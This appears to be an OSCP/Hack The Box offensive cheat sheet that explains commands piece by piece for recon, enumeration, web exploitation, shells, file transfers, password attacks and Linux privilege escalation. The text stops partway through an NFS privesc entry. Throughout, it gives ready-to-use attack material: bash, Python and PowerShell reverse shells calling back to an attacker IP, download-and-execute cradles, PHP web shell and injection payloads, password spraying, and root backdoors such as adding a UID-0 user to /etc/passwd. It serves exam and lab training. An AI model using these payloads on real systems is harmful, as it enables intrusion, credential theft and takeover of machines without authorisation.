# Command Arsenal

> OSCP offensive technique reference — every command decoded

A searchable reference of the offensive techniques that recur across the OSCP / HTB box methodology, each decoded piece-by-piece. Legend: $IP = the target, 10.10.14.x / $LHOST = you (tun0).

**How to use:** jump to a phase below, or just `Ctrl-F` / use GitHub's file search for a keyword (`nmap`, `smb`, `kerberoast`, `suid` …) — every technique is tagged, so a search for a tool name surfaces each place it's used.

*76 techniques · generated 2026-11-28*

## Contents

- [Recon](#recon) (3)
- [Enumeration](#enumeration) (20)
- [Web Exploitation](#web-exploitation) (8)
- [Finding & Modifying Exploits](#finding--modifying-exploits) (4)
- [Access & Shells](#access--shells) (7)
- [File Transfers](#file-transfers) (4)
- [Password Attacks](#password-attacks) (5)
- [Linux Privesc](#linux-privesc) (8)
- [Windows Privesc](#windows-privesc) (6)
- [Active Directory](#active-directory) (6)
- [Pivoting & Tunneling](#pivoting--tunneling) (5)


## Recon

### Ping sweep a subnet
`tags:` host-discovery, nmap, ping, sweep, subnet

```bash
nmap -sn 10.10.10.0/24 -oA nmap/hosts
```

- `-sn` — no port scan - host discovery only (ICMP + ARP + a couple of probes)
- `10.10.10.0/24` — the whole /24, i.e. .0 to .255
- `-oA` — save normal/greppable/XML output under one basename

**Why:** First move on a lab network or an AD range: find which hosts are alive before you scan ports. On a local segment ARP makes this reliable even when ICMP is filtered.

### ARP scan on the local segment
`tags:` host-discovery, arp, netdiscover, layer2

```bash
sudo netdiscover -r 10.10.10.0/24
```

- `-r` — range to scan
- `sudo` — raw ARP needs root

**Why:** ARP can't be firewalled on your own broadcast domain, so this finds hosts that drop ICMP. Only works when you're layer-2 adjacent (same VLAN / VPN segment).

### fping fast liveness check
`tags:` host-discovery, fping, sweep, scriptable

```bash
fping -asgq 10.10.10.0/24
```

- `-a` — show only alive hosts
- `-s` — print stats at the end
- `-g` — generate the target list from the range
- `-q` — quiet - no per-probe noise

**Why:** Pipe the alive list straight into a scan loop. Lighter than nmap when you only need 'who's up'.


## Enumeration

### Two-stage Nmap (the hero scan)
`tags:` nmap, port-scan, tcp, recon, enumeration

```bash
nmap -p- --min-rate 10000 -oA nmap/alltcp $IP
nmap -p 22,80,443 -sCV -oA nmap/scripts $IP
```

- `-p-` — all 65535 TCP ports
- `--min-rate 10000` — >=10k packets/sec so the full sweep finishes in ~30s, not 20 min
- `-sC` — run the default NSE script set
- `-sV` — version-detect each open service (-sCV = both)
- `-oA` — save all three output formats

**Why:** Running scripts against 65k ports is slow and loud. Find the open ports fast, then go deep on only those. This single pattern opens almost every box.

### UDP top-ports scan
`tags:` nmap, udp, snmp, tftp, port-scan

```bash
sudo nmap -sU --top-ports 100 -oA nmap/udp $IP
```

- `-sU` — UDP scan (needs root for raw sockets)
- `--top-ports 100` — the 100 most common UDP ports - a full -sU is painfully slow

**Why:** Services like SNMP (161), TFTP (69), IKE (500) and DNS live on UDP and never show in a TCP scan. SNMP in particular hands out a goldmine with the right community string.

### Nmap vuln / safe NSE scripts
`tags:` nmap, nse, vuln, scripts

```bash
nmap -sV --script vuln -oA nmap/vuln $IP
```

- `--script vuln` — run every NSE script in the 'vuln' category
- `-sV` — versions first so the scripts know what to test

**Why:** A quick CVE sanity check (e.g. ms17-010, shellshock, heartbleed). Treat hits as leads to verify by hand - NSE gives false positives and OSCP won't accept 'nmap said so'.

### Pin the hostname in /etc/hosts
`tags:` hosts, vhost, dns, web, etc-hosts

```bash
echo "10.10.10.10 box.htb www.box.htb" | sudo tee -a /etc/hosts
```

- `tee -a` — append the line to /etc/hosts (needs sudo)
- `box.htb www.box.htb` — every name the app uses - add them all

**Why:** Half of web boxes redirect or 403 until you reach them by name instead of IP (name-based virtual hosting). The moment you see a redirect to a hostname, add it here.

### Directory brute-force with feroxbuster
`tags:` feroxbuster, web, content-discovery, fuzzing, dirbusting

```bash
feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html
```

- `-u` — base URL
- `-w` — wordlist
- `-x php,txt,html` — append each extension to every word
- `(default)` — feroxbuster recurses automatically into every directory it finds

**Why:** Recursion is the point: it finds /admin, then immediately fuzzes inside /admin. Catch-all first tool for hidden paths, backups and panels.

### Directory brute-force with gobuster / ffuf
`tags:` gobuster, ffuf, web, content-discovery, fuzzing

```bash
gobuster dir -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -e .php,.txt
```

- `FUZZ` — ffuf's injection marker - replaced by each word
- `-x / -e` — extensions to append
- `-u` — target URL

**Why:** Same job, different tools - have a backup when one chokes on a weird server. ffuf is faster and its filters (-fc, -fs, -mc) are better for noisy apps.

### Virtual-host (vhost) fuzzing
`tags:` ffuf, vhost, subdomain, web, host-header, fuzzing

```bash
ffuf -u http://$IP -H "Host: FUZZ.box.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 1234
```

- `-H "Host: FUZZ.box.htb"` — fuzz the Host header - same IP, different sites
- `-fs 1234` — filter out the default-response size so only real vhosts show
- `-w` — subdomain wordlist

**Why:** One IP can serve many apps keyed on the Host header. First run it, note the baseline response size, then set -fs to that size to hide the noise. Add every hit to /etc/hosts.

**Gotcha:** If -fs hides everything, the baseline varies per request - switch to filtering by word count (-fw) or line count (-fl) instead.

### Parameter fuzzing
`tags:` ffuf, parameter, web, fuzzing, lfi, idor

```bash
ffuf -u 'http://$IP/index.php?FUZZ=key' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0
```

- `?FUZZ=key` — fuzz the parameter name
- `-fs 0` — hide empty responses
- `burp-parameter-names.txt` — common GET/POST param names

**Why:** Finds hidden parameters that unlock LFI, IDOR or debug behaviour (?file=, ?debug=, ?admin=). The app often behaves differently the instant a known param appears.

### Fingerprint the web stack
`tags:` whatweb, nikto, web, fingerprint, recon

```bash
whatweb http://$IP
nikto -h http://$IP
```

- `whatweb` — identify CMS, framework, server, versions, headers
- `nikto -h` — scan for known-bad files, outdated software, misconfigs

**Why:** Thirty seconds that often names the CMS and version, which goes straight into searchsploit. nikto is noisy but surfaces /backup, default files and dangerous methods.

### WordPress enumeration
`tags:` wpscan, wordpress, web, cms, enumeration

```bash
wpscan --url http://$IP -e ap,at,u --plugins-detection aggressive
```

- `-e ap` — enumerate all plugins
- `-e at` — all themes
- `-e u` — users
- `--plugins-detection aggressive` — probe plugin paths directly, not just the homepage

**Why:** Vulnerable plugins are the usual way into WordPress. Enumerated usernames feed a password attack on /wp-login.php.

### SMB share listing
`tags:` smb, smbclient, smbmap, shares, enumeration, windows

```bash
smbclient -L //$IP/ -N
smbmap -H $IP -u guest
nxc smb $IP -u '' -p '' --shares
```

- `-L` — list shares
- `-N` — no password (null session)
- `-u '' -p ''` — null/anonymous creds
- `--shares / smbmap` — also show your READ/WRITE access per share

**Why:** Null and guest sessions still read shares on a huge number of boxes. smbmap/nxc tell you where you can WRITE, which is often the foothold (drop a payload, poison a share).

### Connect to and loot an SMB share
`tags:` smb, smbclient, download, loot, mget

```bash
smbclient //$IP/share -N
smb> prompt off
smb> recurse on
smb> mget *
```

- `prompt off` — don't ask y/n for every file
- `recurse on` — walk subdirectories
- `mget *` — download everything

**Why:** Grab the whole share in one go, then grep offline for passwords, configs, scripts and keys. Config files on open shares are a classic credential source.

### RID-cycle users over RPC
`tags:` rpcclient, rpc, users, enumeration, windows, smb

```bash
rpcclient -U "" -N $IP
rpcclient $> enumdomusers
rpcclient $> querydispinfo
```

- `-U "" -N` — null session, no password
- `enumdomusers` — list domain/local users (and their RIDs)
- `querydispinfo` — user descriptions - sometimes hold passwords

**Why:** A null RPC session often dumps the full user list, which becomes your spray list. Always read the description fields - admins leave 'default pw is ...' there.

### enum4linux-ng one-shot
`tags:` enum4linux, smb, windows, enumeration, rpc

```bash
enum4linux-ng -A $IP
```

- `-A` — do everything - users, groups, shares, policy, OS, RID cycling

**Why:** The fire-and-forget SMB/RPC enumerator. Run it while you look elsewhere; come back to a full picture of users, shares and password policy.

### NFS exports
`tags:` nfs, showmount, mount, enumeration, linux

```bash
showmount -e $IP
sudo mount -t nfs $IP:/export /mnt/nfs -o nolock
```

- `showmount -e` — list exported NFS shares
- `mount -t nfs` — mount the export locally
- `-o nolock` — skip the lock manager (avoids hangs)

**Why:** Open exports are read/write loot. If root_squash is off you can plant a SUID binary as root here - see the Linux Privesc entry for the full chain.

### SNMP walk
`tags:` snmp, snmpwalk, udp, enumeration, community-string

```bash
snmpwalk -v2c -c public $IP
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25
```

- `-v2c` — SNMP version 2c
- `-c public` — the community string (default 'public'/'private')
- `1.3.6.1.4.1.77.1.2.25` — the OID for the Windows user list

**Why:** SNMP leaks processes (with command-line passwords), listening ports, software and user accounts. Brute the community string with onesixtyone if 'public' fails.

### LDAP anonymous bind
`tags:` ldap, ldapsearch, enumeration, active-directory

```bash
ldapsearch -x -H ldap://$IP -s base namingcontexts
ldapsearch -x -H ldap://$IP -b "dc=box,dc=htb"
```

- `-x` — simple (anonymous) auth
- `-H` — the LDAP URI
- `-s base namingcontexts` — ask the server for its base DN first
- `-b` — search base to dump

**Why:** Ask the server for its naming context, then dump it. Anonymous LDAP often reveals users, groups and sometimes passwords in description fields on AD boxes.

### DNS zone transfer
`tags:` dns, dig, axfr, zone-transfer, enumeration

```bash
dig axfr box.htb @$IP
dnsrecon -d box.htb -n $IP -t axfr
```

- `axfr` — request a full zone transfer
- `@$IP` — ask this specific DNS server
- `-d / -n` — domain / nameserver

**Why:** A misconfigured DNS server hands over every record - subdomains, internal hosts, mail servers - in one request. Instant map of the environment.

### Anonymous FTP
`tags:` ftp, anonymous, enumeration, download

```bash
ftp $IP      # user: anonymous  pass: anything
wget -r ftp://anonymous:anon@$IP/
```

- `anonymous` — the default anon username
- `wget -r` — recursively mirror the whole FTP tree

**Why:** Anonymous FTP is common and often world-writable. Readable = source code and creds; writable + a web root = drop a web shell.

### MSSQL foothold & xp_cmdshell
`tags:` mssql, mssqlclient, xp-cmdshell, database, rce, impacket

```bash
mssqlclient.py box.htb/user:pass@$IP -windows-auth
SQL> EXEC sp_configure 'show advanced options',1; RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
SQL> EXEC xp_cmdshell 'whoami';
```

- `mssqlclient.py -windows-auth` — log into MSSQL (1433) with domain/local creds
- `sp_configure 'xp_cmdshell',1` — re-enable the command-exec stored procedure
- `EXEC xp_cmdshell 'cmd'` — run OS commands as the SQL service account

**Why:** MSSQL service accounts usually hold SeImpersonate, so xp_cmdshell RCE feeds straight into a Potato to SYSTEM. Also try 'enable_xp_cmdshell' in nxc's mssql module.


## Web Exploitation

### Local File Inclusion (LFI)
`tags:` lfi, web, path-traversal, file-read, php

```bash
http://$IP/index.php?page=../../../../etc/passwd
http://$IP/index.php?page=....//....//....//etc/passwd
```

- `../` — climb one directory; stack enough to reach filesystem root
- `....//` — bypass a naive one-pass strip of '../'

**Why:** Read any file the web user can: /etc/passwd to enumerate users, app configs for DB creds, SSH keys. Confirm with /etc/passwd, then pivot to RCE (log poisoning / wrappers below).

**Gotcha:** If the extension is appended (page=../../etc/passwd.php), try a null byte on old PHP or a path-truncation/wrapper trick.

### LFI to RCE via PHP wrappers
`tags:` lfi, rce, php-filter, php-wrapper, web, base64

```bash
php://filter/convert.base64-encode/resource=index.php
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
```

- `php://filter/convert.base64-encode` — read PHP source without executing it (leaks secrets)
- `resource=` — the file to read
- `data://...base64,` — smuggle a <?php system($_GET['c']);?> payload as the 'file'

**Why:** Two jobs: the filter wrapper exfiltrates source code (find hardcoded creds/logic); the data wrapper turns a read into code execution when allow_url_include is on.

### LFI to RCE via log poisoning
`tags:` lfi, rce, log-poisoning, web, php

```bash
curl http://$IP/ -A "<?php system(\$_GET['c']); ?>"
http://$IP/index.php?page=/var/log/apache2/access.log&c=id
```

- `-A "<?php...?>"` — write PHP into the User-Agent, which the server logs
- `page=/var/log/.../access.log` — then include the log so the PHP runs
- `&c=id` — the command, read by $_GET['c']

**Why:** When you can include a file but not upload one, poison a file the server writes (access log, mail, /proc/self/environ) with PHP, then include it.

### Manual UNION SQL injection
`tags:` sqli, sql-injection, union, web, database, manual

```bash
' ORDER BY 5-- -
' UNION SELECT 1,2,3,4,5-- -
' UNION SELECT 1,username,password,4,5 FROM users-- -
```

- `' ` — break out of the string context
- `ORDER BY n` — find the column count - error when n is too high
- `UNION SELECT` — bolt your own row onto the result set
- `-- -` — comment out the rest of the original query

**Why:** OSCP bans sqlmap, so do it by hand: count columns, find which ones print, then pull data from information_schema. Manual SQLi also teaches you exactly what the app is doing.

**Gotcha:** Column count must match and types must be compatible - use NULLs (UNION SELECT NULL,NULL,...) if numbers error out.

### Command injection
`tags:` command-injection, rce, web, injection

```bash
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 $(id)
127.0.0.1 `id`
```

- `;` — command separator - run mine after theirs
- `|` — pipe their output into my command
- `` $( ) / ` ` `` — command substitution - works even inside quotes

**Why:** Anywhere user input hits a shell (ping tools, converters, filename handlers). Confirm with a clean command like id, then go to a reverse shell.

**Gotcha:** Blind? Prove it out-of-band: `ping -c1 10.10.14.x` and watch tcpdump, or `curl 10.10.14.x/$(whoami)` on your http server.

### File upload bypass
`tags:` file-upload, web-shell, rce, web, bypass

```bash
shell.phtml / shell.php5 / shell.pHp
Content-Type: image/png  (keep PHP body)
GIF89a;<?php system($_GET['c']); ?>
```

- `.phtml/.php5/.pHp` — alternate PHP extensions a blocklist may miss
- `Content-Type: image/png` — fake the MIME type past a weak check
- `GIF89a;` — a magic-byte prefix so content-sniffing thinks it's an image

**Why:** Chain the bypasses: wrong extension check, MIME check, magic-byte check - defeat each in turn. Once uploaded, browse to it and you have RCE.

### Server-Side Template Injection (SSTI)
`tags:` ssti, rce, web, jinja2, template

```bash
{{7*7}}        -> 49 confirms
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

- `{{7*7}}` — if it renders 49, templates evaluate your input
- `__globals__['os'].popen` — walk Python internals to reach os and run a command

**Why:** Probe with a math expression per engine ({{7*7}}, ${7*7}, #{7*7}). A hit usually means full RCE via the language's object model.

### Default / reused credentials
`tags:` credentials, default-creds, web, login, auth

```bash
admin:admin  admin:password  tomcat:s3cret  root:root
(try looted creds everywhere - web, SSH, SMB, DB)
```

- `looted creds everywhere` — credential reuse across services is the #1 lateral move

**Why:** Before brute-forcing, try defaults and anything you've already looted. A password found in a config file almost always unlocks a second service.


## Finding & Modifying Exploits

### Search for a public exploit
`tags:` searchsploit, exploit-db, cve, exploits

```bash
searchsploit "apache 2.4"
searchsploit -m 50383
searchsploit -p 50383
```

- `searchsploit <terms>` — search the offline Exploit-DB mirror
- `-m <id>` — mirror (copy) the exploit into the current dir
- `-p <id>` — print the full path + URL

**Why:** Map the exact service version (from -sV) to a known exploit. Copy it locally with -m so you can read and edit it before running - never run exploit code blind.

### Read before you run - edit the exploit
`tags:` exploit, modify, rhost, lhost, shellcode

```bash
# in the script, fix these before running:
RHOST / target IP + port
LHOST / LPORT  (your tun0 IP)
payload / shellcode, and any hardcoded URL or path
```

- `RHOST/LHOST` — point it at the box and at YOU
- `payload` — swap in your own reverse-shell/command
- `hardcoded paths` — exploit authors leave /tmp, usernames, offsets baked in

**Why:** Most Exploit-DB scripts don't work out of the box. Read the whole thing, understand what it does, then set the target, your listener, and the payload. This is explicitly an OSCP skill.

### Compile a C exploit (Linux + Windows)
`tags:` gcc, compile, mingw, exploit, cross-compile

```bash
gcc exploit.c -o exploit
i686-w64-mingw32-gcc exploit.c -o exploit.exe -lws2_32
```

- `gcc` — compile for Linux
- `i686-w64-mingw32-gcc` — cross-compile a Windows .exe from Kali
- `-lws2_32` — link the Windows sockets library (needed for network code)

**Why:** Kernel and privesc exploits usually ship as C source. Compile Linux ones on a matching glibc if you can; cross-compile Windows ones with mingw so you never need a Windows box.

### Generate payloads with msfvenom
`tags:` msfvenom, payload, reverse-shell, exe, elf, aspx

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f exe -o s.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f elf -o s.elf
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f war -o s.war
```

- `-p` — the payload (staged uses '/meterpreter', stageless '_reverse_tcp')
- `LHOST/LPORT` — your listener
- `-f` — output format: exe, elf, war, aspx, raw, psh
- `-o` — output file

**Why:** Build the right file for the target: exe/elf for native, war/aspx/jsp for app servers (Tomcat/IIS). Pair a non-meterpreter payload with a plain nc listener to stay inside OSCP's tooling limits.

**Gotcha:** Add '-e'/'-b' only if bad characters are a real problem - on OSCP most shells don't need an encoder, and encoders get flagged as 'just run metasploit' thinking.


## Access & Shells

### Reverse shell one-liners (Linux)
`tags:` reverse-shell, bash, nc, python, shell, revshell

```bash
bash -i >& /dev/tcp/10.10.14.x/443 0>&1
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.x 443 >/tmp/f
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.10.14.x",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```

- `bash -i` — interactive bash
- `>& /dev/tcp/IP/PORT` — redirect all I/O to a TCP socket (bash's built-in networking)
- `0>&1` — wire stdin to that same socket
- `mkfifo` — named pipe - the portable version when /dev/tcp is unavailable

**Why:** The bash /dev/tcp one is cleanest when bash exists. The mkfifo one works on /bin/sh. The python one lands you a PTY immediately. Keep revshells.com in mind for other languages.

**Gotcha:** URL-encode the payload when sending it through a web parameter, or the &, ; and spaces will break it.

### Reverse shell one-liners (Windows)
`tags:` reverse-shell, powershell, windows, shell, revshell

```bash
powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('10.10.14.x',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}"
```

- `-nop` — no profile - skip any startup script that might interfere
- `-c` — run this command string
- `TCPClient / GetStream` — open a socket back to you
- `iex $d` — Invoke-Expression on whatever you type - that's the shell loop

**Why:** The reliable PowerShell reverse shell. Base64-encode it (-enc) when quoting through another command is painful. Pairs with a plain nc listener.

**Gotcha:** Encode with: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd)) then run powershell -enc <b64>.

### Catch the shell (listeners)
`tags:` listener, nc, netcat, rlwrap, pwncat, handler

```bash
nc -lvnp 443
rlwrap nc -lvnp 443
pwncat-cs -lp 443
```

- `-l` — listen
- `-v` — verbose
- `-n` — no DNS
- `-p 443` — on this port
- `rlwrap` — wraps nc to give arrow keys + command history in the caught shell
- `pwncat-cs` — auto-stabilises the TTY and adds up/download helpers

**Why:** 443/80 are the ports egress filters usually allow out. rlwrap makes a raw shell bearable; pwncat does the TTY upgrade for you.

### Stabilise a dumb shell (full TTY upgrade)
`tags:` tty, pty, shell-upgrade, stty, socat, interactive

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
# press Enter, then:
export TERM=xterm; stty rows 50 cols 200
```

- `pty.spawn("/bin/bash")` — allocate a real pseudo-terminal so su/ssh/sudo/vi work
- `Ctrl+Z` — background the shell to your own terminal
- `stty raw -echo` — put YOUR terminal in raw mode - keys pass through, no double echo
- `fg` — foreground the shell again
- `export TERM=xterm` — so clear/less/vi can draw
- `stty rows/cols` — match your window size (get yours with 'stty size')

**Why:** A raw nc shell has no job control, no tab-complete, and Ctrl-C kills it. This five-step dance turns it into a proper terminal. The single most-used post-foothold technique.

**Gotcha:** No python? Use: script -qc /bin/bash /dev/null  as step 1. Best of all is a full socat TTY if socat is on both ends.

### socat full TTY shell
`tags:` socat, tty, reverse-shell, shell-upgrade, stable

```bash
# listener (you):
socat file:`tty`,raw,echo=0 tcp-listen:443
# target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.x:443
```

- `` file:`tty`,raw,echo=0 `` — bind your real terminal, raw, no echo
- `exec:'bash -li'` — spawn a login-interactive bash
- `pty,stderr,setsid,sigint,sane` — give it a PTY, forward stderr, new session, pass Ctrl-C, sane modes

**Why:** A fully interactive shell from the start - no stty dance, Ctrl-C behaves, editors work. Needs the socat binary on the target (push the static build if it's missing).

### WinRM shell with evil-winrm
`tags:` evil-winrm, winrm, windows, shell, 5985, lateral-movement

```bash
evil-winrm -i $IP -u user -p pass
evil-winrm -i $IP -u user -H <NTLM>
*Evil-WinRM* PS> upload linpeas.exe   ;   download loot.txt
```

- `-i / -u / -p` — target / user / password
- `-H <NTLM>` — pass-the-hash instead of a password
- `upload / download` — built-in file transfer over the WinRM channel

**Why:** The clean way onto a Windows box when the user is in Remote Management Users (port 5985). Full PowerShell with upload/download baked in - no shell-stabilising needed.

### RDP from Kali with xfreerdp
`tags:` rdp, xfreerdp, windows, 3389, pass-the-hash, gui

```bash
xfreerdp /u:user /p:pass /v:$IP /dynamic-resolution +clipboard /drive:share,.
xfreerdp /u:Administrator /pth:<NTLM> /v:$IP
```

- `/u /p /v` — user / password / target
- `/pth:<NTLM>` — pass-the-hash over RDP (if Restricted Admin is on)
- `+clipboard` — share the clipboard - paste commands straight in
- `/drive:share,.` — mount your current dir as a drive inside the session

**Why:** A GUI session is sometimes the only way to reach a local-only app or finish a privesc that needs a desktop. The mounted drive is the fastest way to move tools in and loot out.


## File Transfers

### HTTP pull (the default)
`tags:` http, python, wget, curl, file-transfer, download

```bash
# you:
python3 -m http.server 80
# target:
wget http://10.10.14.x/linpeas.sh -O /tmp/linpeas.sh
curl http://10.10.14.x/linpeas.sh -o /tmp/linpeas.sh
```

- `python3 -m http.server 80` — serve the current directory over HTTP
- `wget -O / curl -o` — save to a chosen path (use /tmp or /dev/shm - writable + often noexec-free)

**Why:** The workhorse. Host your tools once, pull whatever you need. Port 80 blends with normal traffic and is usually allowed outbound.

### Windows download cradles
`tags:` windows, powershell, certutil, download, file-transfer, iwr

```bash
certutil -urlcache -split -f http://10.10.14.x/s.exe C:\Windows\Temp\s.exe
powershell -c "Invoke-WebRequest http://10.10.14.x/s.exe -OutFile C:\Windows\Temp\s.exe"
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x/p.ps1')"
```

- `certutil -urlcache -f` — abuse the cert tool as a downloader (lives on every Windows)
- `Invoke-WebRequest -OutFile` — PowerShell's wget
- `IEX(...DownloadString)` — download and run in memory - never touches disk

**Why:** Windows has no wget, so you borrow LOLBins. The DownloadString/IEX cradle runs scripts in memory, which dodges a lot of disk-based AV.

**Gotcha:** C:\Windows\Temp is world-writable and a safe drop. If AV eats the file, go in-memory with IEX.

### SMB server transfer
`tags:` smb, impacket, smbserver, windows, file-transfer

```bash
# you:
impacket-smbserver share $(pwd) -smb2support
# target:
copy \\10.10.14.x\share\s.exe .
\\10.10.14.x\share\nc.exe -e cmd 10.10.14.x 443
```

- `impacket-smbserver share <dir>` — stand up an SMB share from a folder
- `-smb2support` — speak SMB2/3 for modern Windows
- `\\IP\share\tool` — run a tool straight off the share - no copy needed

**Why:** When HTTP is blocked, SMB usually isn't. You can even execute binaries directly off the share. Add '-user x -password y' if the target needs authenticated SMB.

### No-network transfer (base64)
`tags:` base64, file-transfer, offline, copy-paste

```bash
# source:
base64 -w0 secret.kdbx
# destination (paste the blob):
echo '<blob>' | base64 -d > secret.kdbx
```

- `base64 -w0` — encode to a single line - no wraps to mangle on paste
- `base64 -d` — decode back to the original bytes

**Why:** When there's no route for a file transfer at all, your shell is still a text channel. Encode, paste, decode. Verify with md5sum on both ends for binaries.


## Password Attacks

### Online brute-force with hydra
`tags:` hydra, brute-force, ssh, http-post-form, password

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://$IP
hydra -L users.txt -P rockyou.txt $IP http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```

- `-l / -L` — single username / username list
- `-P` — password list
- `http-post-form` — module: path : POST body with ^USER^/^PASS^ : failure string
- `:Invalid` — the text shown on a FAILED login - hydra treats its absence as success

**Why:** For services (SSH, FTP, RDP) and web login forms. The whole trick on http-post-form is getting the failure string right - capture one failed login in Burp to see the exact body and error.

**Gotcha:** Throttle with -t 4 on SSH or you'll trip lockouts/connection drops and get false negatives.

### Identify then crack a hash
`tags:` hashcat, john, hash, cracking, hashid

```bash
hashid '$6$abc...'   # or: name-that-hash -t '<hash>'
hashcat -m 1800 hash.txt rockyou.txt
john --wordlist=rockyou.txt hash.txt
```

- `hashid / name-that-hash` — identify the hash type
- `-m 1800` — hashcat mode: sha512crypt (/etc/shadow)
- `hashcat / john` — GPU vs CPU - john auto-detects, hashcat is faster with a mode

**Why:** Know the type before you burn hours. Common modes: 0=MD5, 100=SHA1, 1000=NTLM, 1800=sha512crypt, 3200=bcrypt, 13100=Kerberoast, 18200=AS-REP, 5600=NetNTLMv2.

### Extract a crackable hash from a file
`tags:` john, 2john, ssh2john, zip2john, keepass, cracking

```bash
ssh2john id_rsa > hash.txt
zip2john secret.zip > hash.txt
keepass2john Database.kdbx > hash.txt
john --wordlist=rockyou.txt hash.txt
```

- `*2john` — convert an encrypted file (SSH key, zip, KeePass, Office...) into a john hash
- `john --wordlist` — then crack it

**Why:** A password-protected id_rsa, zip, KeePass DB or Office doc is just an offline hash. Convert, crack, open. Looted KeePass/zip is a recurring privesc and lateral step.

### Build a target-specific wordlist
`tags:` cewl, wordlist, rules, mutate, password

```bash
cewl -d 2 -m 5 http://$IP -w words.txt
hashcat --force words.txt -r /usr/share/hashcat/rules/best64.rule --stdout > mutated.txt
```

- `cewl -d 2 -m 5` — spider the site 2 deep, grab words >=5 chars
- `-r best64.rule` — apply 64 common mutations (Password -> P@ssw0rd1 ...)
- `--stdout` — print the mutations instead of cracking

**Why:** When rockyou fails, the password is often on the company website. Scrape it, then mutate with rules to cover capitalisation, numbers and leet.

### Spray / stuff creds across a service
`tags:` password-spray, nxc, crackmapexec, smb, reuse

```bash
nxc smb $IP -u users.txt -p 'Winter2025!' --continue-on-success
nxc smb $IP -u admin -p looted_pass --local-auth
```

- `-u users.txt -p <one pass>` — spray ONE password across many users (avoids lockout)
- `--continue-on-success` — keep going after the first hit
- `--local-auth` — authenticate against the local SAM, not the domain

**Why:** Spraying (one password, many users) is safe against lockout policies; brute-forcing one user isn't. Always re-test looted creds against every host - reuse is everywhere.


## Linux Privesc

### sudo -l (always first)
`tags:` sudo, privesc, gtfobins, linux

```bash
sudo -l
# then look the binary up on GTFOBins, e.g. sudo allows 'less':
sudo less /etc/profile  ->  !/bin/sh
```

- `sudo -l` — what you may run as root (sometimes with NOPASSWD)
- `GTFOBins` — the lookup table from 'binary I can run as root' to 'root shell'
- `!/bin/sh` — less/more/vi/man can shell out while running as root

**Why:** The first command on every Linux foothold. One misconfigured sudo entry is the whole box. If NOPASSWD isn't set you still need the user's password.

### Hunt SUID binaries
`tags:` suid, find, privesc, gtfobins, linux

```bash
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

- `-perm -4000` — the SUID bit - the binary runs as its owner (often root)
- `-type f` — files only
- `2>/dev/null` — hide the permission-denied noise
- `getcap -r /` — also list Linux capabilities (cap_setuid on python = instant root)

**Why:** Any non-standard SUID binary is a privesc lead - check it on GTFOBins. Capabilities are the modern cousin: cap_setuid+ep on perl/python/ruby gives root directly.

### Automated enum: linpeas + pspy
`tags:` linpeas, pspy, privesc, enumeration, cron, linux

```bash
./linpeas.sh -a | tee linpeas.out
./pspy64
```

- `linpeas.sh -a` — run every check; red+yellow = very likely privesc
- `tee` — watch it live and keep a copy to re-read
- `pspy64` — watch processes + cron as a NON-root user, no setup

**Why:** linpeas surfaces the obvious wins; pspy catches the subtle one - a root cron job running a script you can write to. Leave pspy running a few minutes and watch for scheduled tasks.

### Writable cron / PATH hijack
`tags:` cron, path-hijack, privesc, linux, writable

```bash
cat /etc/crontab ; ls -la /etc/cron.*
# root cron runs 'backup' with no absolute path and . in PATH:
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > backup
chmod +x backup
```

- `/etc/crontab` — scheduled jobs + the PATH they use
- `no absolute path` — if cron calls 'backup' not '/usr/bin/backup', you win the name race
- `chmod +s` — make a root-owned SUID bash: /tmp/rootbash -p gives root

**Why:** A root job that runs a world-writable script, or resolves a command via a PATH you control, is a reliable root. The SUID-bash drop is the classic payload.

### Writable /etc/passwd
`tags:` etc-passwd, privesc, linux, writable, root

```bash
openssl passwd -1 -salt x pass123
echo 'hacker:$1$x$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker   # password: pass123
```

- `openssl passwd -1` — make an MD5-crypt hash for the new account
- `...:0:0:...` — UID 0 and GID 0 = root
- `su hacker` — switch to your new root-equivalent user

**Why:** If /etc/passwd is writable you don't need to crack anything - add your own UID-0 user. Rare but instant.

### NFS no_root_squash root
`tags:` nfs, no-root-squash, privesc, suid, linux

```bash
# target /etc/exports shows:  /share *(rw,no_root_squash)
# on YOUR box (as root):
mount -t nfs $IP:/share /mnt; cp /bin/bash /mnt/sh; chmod +s /mnt/sh
# on target:  /share/sh -p
```

- `no_root_squash` — your remote root is treated as root on the share
- `chmod +s as root` — create a root-owned SUID binary on the share
